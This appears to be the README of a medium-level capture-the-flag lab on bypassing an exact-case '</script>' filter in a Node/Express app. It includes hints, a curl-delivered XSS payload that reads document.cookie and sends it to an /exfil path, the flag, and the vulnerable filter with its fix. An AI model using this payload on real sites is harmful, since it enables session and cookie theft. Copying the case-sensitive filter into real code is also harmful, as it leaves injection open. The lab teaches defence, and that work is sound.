# JSON/JS-Context Injection — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — exact-case string filter on `</script>`

## Real-World Context

HTML tag matching has never been case-sensitive — `</SCRIPT>`,
`</Script>`, and `</script>` all close a script element identically, a
rule that predates most of the web security advice written about this
bug. A simple string-replace "fix" that doesn't account for this is
extremely common in practice, because it tests clean against the
exact payload from whatever write-up the developer was reading.

## Objective

StateSync now strips the literal substring `</script>` from the
serialized state. Break out anyway.

Flag: `FLAG{json_context_case_bypass_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11502
```

Visit: `http://localhost:11502`

## Tools to Use

- **Burp Suite** (Repeater) — confirm exact-case `</script>` is now
  stripped; view the raw dashboard source after each attempt
- **curl** — set the payload and trigger/poll the review

## Hints

1. Confirm lowercase `</script>` is gone from the output now.
2. HTML tag names were never case-sensitive. `</ScRiPt>` closes a
   script element exactly as well as `</script>` does.
3. Don't write your own closing `</script>` tag in the payload — the
   filter will strip that one too, since it's still exact-case
   lowercase. Let the page's own existing closing tag (further down in
   the template) close your injected script element for you — end your
   payload with `//` to comment out whatever follows it on that line.

## Curl Hints

```bash
PAYLOAD="</ScRiPt><script>fetch('/exfil?stolen='+document.cookie)//"

curl -s -X POST http://localhost:11502/set-username --data-urlencode "username=$PAYLOAD"

curl -s http://localhost:11502/flag-for-review
sleep 2
curl -s http://localhost:11502/check-solve
```

## What's Actually Happening (read after solving)

```js
function stripScriptClose(json) {
  return json.split('</script>').join('');   // 🚨 exact case only
}
```

Same root lesson as every denylist in this project, with a twist
specific to HTML: the thing being matched against isn't even
case-sensitive in the first place, so an exact-case filter is wrong by
construction, not just incomplete. The fix: match case-insensitively at
minimum (`/<\/script/gi`), though escaping `<` properly (see the easy
tier's fix) avoids needing this kind of filter entirely.
